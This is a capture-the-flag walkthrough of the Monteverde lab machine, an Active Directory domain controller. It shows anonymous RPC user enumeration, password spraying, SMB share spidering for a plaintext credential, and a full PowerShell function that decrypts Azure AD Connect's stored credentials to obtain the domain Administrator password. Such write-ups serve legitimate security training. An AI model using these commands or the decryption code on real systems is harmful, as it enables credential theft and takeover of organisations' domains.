# Monteverde Writeup

## Machine Information

| Machine | Monteverde |
|---|---|
| OS | Windows Server 2019 (Build 17763) |
| Difficulty | Medium |
| Target | 10.129.228.111 (`MONTEVERDE.MEGABANK.LOCAL`) |

> [!Note]
> This is a complete walkthrough of the machine, including the dead ends, wrong turns, and retries I hit along the way. enjoy... btw this is the first time i met Entra ID

---

## Enumeration

### Nmap

Nmap showed a Windows Server 2019 Domain Controller for `MEGABANK.LOCAL` with DNS, Kerberos, RPC, LDAP, SMB, WinRM, and ADWS. SMB signing was required, null authentication was enabled, and the DC clock was about 58 minutes ahead of mine.

```
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-23 07:10:44Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: MEGABANK.LOCAL)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0
9389/tcp  open  mc-nmf        .NET Message Framing
Service Info: Host: MONTEVERDE; OS: Windows; CPE: cpe:/o:microsoft:windows
| smb2-time: date: 2026-12-23T07:11:37
|_clock-skew: 58m12s
| smb2-security-mode: 3.1.1: Message signing enabled and required
```

I added the hostname to `/etc/hosts` and checked null/guest SMB. Null session authenticated, but share enumeration was denied (`STATUS_ACCESS_DENIED`) and `guest` was disabled.

```bash
export domain='MEGABANK.LOCAL'
nxc smb $ip -u '' -p ''
nxc smb $ip -u 'guest' -p ''
nxc smb $ip -u '' -p '' --shares
```

### Anonymous RPC User Enumeration

Because null SMB sessions were allowed, `rpcclient -N -U ""` let me call `enumdomusers` and `querydispinfo` without credentials. That gave me a clean user list, including an unusual service account `AAD_987d7f2f57d2` described as *"Service account for the Synchronization Service running on computer MONTEVERDE"*.

```
rpcclient $> enumdomusers
user:[Guest] rid:[0x1f5]
user:[AAD_987d7f2f57d2] rid:[0x450]
user:[mhope] rid:[0x641]
user:[SABatchJobs] rid:[0xa2a]
user:[svc-ata] rid:[0xa2b]
user:[svc-bexec] rid:[0xa2c]
user:[svc-netapp] rid:[0xa2d]
user:[dgalanos] rid:[0xa35]
user:[roleary] rid:[0xa36]
user:[smorgan] rid:[0xa37]
```

I cleaned the `querydispinfo` output into a plain username list by stripping whitespace and cutting on `Name`, then tried quick wins.

![Anonymous RPC user list highlighting the AAD sync account](./images/svc_AAD.png)
![Cleaning RPC output into a username list](./images/parsing_username.png)

i tried `GetNPUsers.py -request` nobody had `UF_DONT_REQUIRE_PREAUTH` set (`Guest` returned `KDC_ERR_CLIENT_REVOKED`), so AS-REP Roasting was a dead end. I then tried each username as its own password with `nxc smb --no-bruteforce`, and `SABatchJobs:SABatchJobs` hit.

```bash
GetNPUsers.py $domain/ -usersfile user.txt -dc-ip $ip -request
nxc smb $ip -u user.txt -p user.txt --no-bruteforce
# [+] MEGABANK.LOCAL\SABatchJobs:SABatchJobs
```

## Initial Foothold

### Share Spidering > `mhope`'s Azure Credential

I ran `spider_plus` to download everything under the size limit, which pulled `users$/mhope/azure.xml`. That XML was a serialized `Microsoft.Azure.Commands.ActiveDirectory PSADPasswordCredential` object containing a plaintext password.

```bash
nxc smb $ip -u SABatchJobs -p SABatchJobs --shares
nxc smb $ip -u SABatchJobs -p SABatchJobs -M spider_plus \
  -o OUTPUT_FOLDER=shares DOWNLOAD_FLAG=True
cat 'shares/10.129.228.111/users$/mhope/azure.xml'
# <S N="Password">4n0therD4y@n0th3r$</S>
```

![Plaintext Azure credential in azure.xml](./images/mhope_creds.png)

That password worked for `mhope` over WinRM, and I read `user.txt` from the Desktop.

```bash
evil-winrm-py -i $ip -u mhope -p '4n0therD4y@n0th3r$'
type C:\Users\mhope\Desktop\user.txt
# 0fb502c9ea782c5e8cc2baa8e1181417
```

---

## Privilege Escalation

### AD Enumeration as `mhope`

I checked a few standard AD primitives with `nxc ldap`. The `sccm`, `tombstone`, and `laps` modules did not turn up anything useful, while `user-desc` confirmed the description of `AAD_987d7f2f57d2` as the Azure AD Connect Synchronization Service account.

```bash
nxc ldap $ip -u mhope -p '4n0therD4y@n0th3r$' -M sccm
nxc ldap $ip -u mhope -p '4n0therD4y@n0th3r$' -M tombstone
nxc ldap $ip -u mhope -p '4n0therD4y@n0th3r$' -M laps
nxc ldap $ip -u mhope -p '4n0therD4y@n0th3r$' -M user-desc
```

`bloodyad get writable` only showed WRITE over `mhope`'s own object and CREATE_CHILD on the DNS zones, so there was no direct ACL abuse path. More interesting was `get membership`: both `mhope` and `AAD_987d7f2f57d2` were members of **`Azure Admins`**, and `mhope` was also in `Remote Management Users` (explaining WinRM access).

```bash
bloodyad --host $ip -u mhope -p '4n0therD4y@n0th3r$' get writable
bloodyad --host $ip -u mhope -p '4n0therD4y@n0th3r$' get membership mhope
bloodyad --host $ip -u mhope -p '4n0therD4y@n0th3r$' get membership AAD_987d7f2f57d2
```

![Writable AD objects for mhope](./images/writable.png)
![Both mhope and the AAD sync account in Azure Admins](./images/membership.png)

### Azure AD Connect Credential Extraction

Service enum in the registry revealed the `ADSync` service running `C:\Program Files\Microsoft Azure AD Sync\Bin\miiserver.exe` as `MEGABANK\AAD_987d7f2f57d2`, version `1.1.882.0`. That service account's `Azure Admins` membership and its role in syncing with Azure AD pointed straight at **Azure AD Connect credential decryption**.

```powershell
Get-ChildItem -Path HKLM:\SYSTEM\CurrentControlSet\Services\ | Where-Object {$_.Name -like "*AD*"}
Get-ItemProperty -Path HKLM:\SYSTEM\CurrentControlSet\Services\ADSync
Get-ItemProperty -Path "C:\Program Files\Microsoft Azure AD Sync\Bin\miiserver.exe" | fl -property *
```

![ADSync service configuration](./images/ADSync.png)
![miiserver.exe version 1.1.882.0](./images/miiserver.png)

I first used a ready-made script, `AzureADConnect.ps1`, uploaded to `C:\programdata\` and invoked with `Azure-ADConnect -server 10.129.228.111 -db ADSync`, which immediately printed the domain Administrator credentials.

```powershell
upload /home/wakamiya/HTB/Monteverde/AzureADConnect.ps1
Azure-ADConnect -server 10.129.228.111 -db ADSync
# [+] Domain:  MEGABANK.LOCAL
# [+] Username: administrator
# [+] Password: d0m@in4dminyeah!
```

![AzureADConnect script outputting Administrator credentials](./images/admin.png)

To understand the mechanism instead of treating the script as a black box, I also reproduced the extraction manually using xpn's Azure AD Connect credential PoC. The `ADSync` SQL database stores the encryption key material in `mms_server_configuration`, which I read with `sqlcmd`.

```powershell
sqlcmd -S MONTEVERDE -Q "use ADsync; select instance_id,keyset_id,entropy from mms_server_configuration"
# instance_id 1852B527-DD4F-4ECF-B541-EFCCBFF29E31  keyset_id 1  entropy 194EC2FC-F186-46CF-B44D-071EB61F49CD
```

I then replaced the PoC's `(localdb)\.\ADSync` connection with a trusted local SQL connection (`Server=MONTEVERDE;Database=ADSync;Trusted_Connection=true`) and hardcoded the three values above. Loading `C:\Program Files\Microsoft Azure AD Sync\Bin\mcrypt.dll` gives access to `Microsoft.DirectoryServices.MetadirectoryServices.Cryptography.KeyManager`, whose `LoadKeySet(entropy, instance_id, key_id)` and `GetKey(1, ...)` decrypt the `encrypted_configuration` blob from `mms_management_agent WHERE ma_type = 'AD'` parsing the resulting XML yields the forest login domain, username, and password.

```powershell
Function DumpAD {
  $key_id = 1
  $instance_id = [GUID] "1852B527-DD4F-4ECF-B541-EFCCBFF29E31"
  $entropy = [GUID] "194EC2FC-F186-46CF-B44D-071EB61F49CD"
  $client = new-object System.Data.SqlClient.SqlConnection -ArgumentList "Server=MONTEVERDE;Database=ADSync;Trusted_Connection=true"
  $client.Open()
  $cmd = $client.CreateCommand()
  $cmd.CommandText = "SELECT private_configuration_xml, encrypted_configuration FROM mms_management_agent WHERE ma_type = 'AD'"
  $reader = $cmd.ExecuteReader(); $reader.Read() | Out-Null
  $config = $reader.GetString(0); $crypted = $reader.GetString(1); $reader.Close()
  add-type -path 'C:\Program Files\Microsoft Azure AD Sync\Bin\mcrypt.dll'
  $km = New-Object -TypeName Microsoft.DirectoryServices.MetadirectoryServices.Cryptography.KeyManager
  $km.LoadKeySet($entropy, $instance_id, $key_id)
  $key = $null; $km.GetActiveCredentialKey([ref]$key)
  $key2 = $null; $km.GetKey(1, [ref]$key2)
  $decrypted = $null; $key2.DecryptBase64ToString($crypted, [ref]$decrypted)
  $domain = select-xml -Content $config -XPath "//parameter[@name='forest-login-domain']" | select @{Name='Domain';Expression={$_.node.InnerXML}}
  $username = select-xml -Content $config -XPath "//parameter[@name='forest-login-user']" | select @{Name='Username';Expression={$_.node.InnerXML}}
  $password = select-xml -Content $decrypted -XPath "//attribute" | select @{Name='Password';Expression={$_.node.InnerText}}
  Write-Host ("Domain: " + $domain.Domain)
  Write-Host ("Username: " + $username.Username)
  Write-Host ("Password: " + $password.Password)
}
```

I saved this as `adconnect.ps1`, loaded it with `evil-winrm -s`, and ran `DumpAD`, which confirmed the same Administrator password.

![Manually assembled DumpAD function](./images/script_maker.png)
![DumpAD decrypting Administrator credentials](./images/admin2.png)

## Root

I connected over WinRM as `Administrator` and read `root.txt`.

```bash
evil-winrm -i $ip -u Administrator -p 'd0m@in4dminyeah!'
type C:\Users\Administrator\Desktop\root.txt
# 721a9271c92a55d758daa235158dcb1d
```

![Root flag as Administrator](./images/final.png)

---

## Lessons Learned

- **Anonymous RPC often beats null SMB shares.** `rpcclient -N -U ""` gave the full user list even when `nxc smb --shares` was denied, which made the username-as-password check possible.
- **PowerShell XML exports are credential gold.** `azure.xml` was a serialized `PSADPasswordCredential` object left in a user's share, giving the foothold directly.
- **Group membership reveals the real target.** Both `mhope` and `AAD_987d7f2f57d2` being in `Azure Admins` was the link from the low-privilege user to the Azure AD Connect service account.
- **Azure AD Connect stores reversible AD credentials.** The `ADSync` SQL database plus `mcrypt.dll` `KeyManager` allows decryption of the configured forest account, which here was the domain Administrator patching the PoC's connection string to a trusted local SQL connection was enough.

---

## Tools & References

| Tool | Purpose |
|---|---|
| nmap | Port and service discovery, SMB clock skew and signing check |
| rpcclient | Anonymous SAM user enumeration (`enumdomusers`, `querydispinfo`) |
| GetNPUsers.py | AS-REP Roasting check |
| nxc | SMB/LDAP credential checks, share spidering, AD module enumeration |
| spider_plus | Recursive SMB share download |
| evil-winrm, evil-winrm-py | PowerShell remoting for foothold and root |
| bloodyad | AD writable objects and group membership enumeration |
| sqlcmd | Querying the local `ADSync` SQL instance |
| PowerShell + `mcrypt.dll` | Azure AD Connect credential decryption (`KeyManager`) |

**References:**
- [Azure AD Connect for Red Team (@xpn)](https://blog.xpnsec.com/azuread-connect-for-redteam/)
- [NetExec documentation](https://github.com/Pennyw0rth/NetExec)
- [bloodyAD](https://github.com/CravateRouge/bloodyAD)
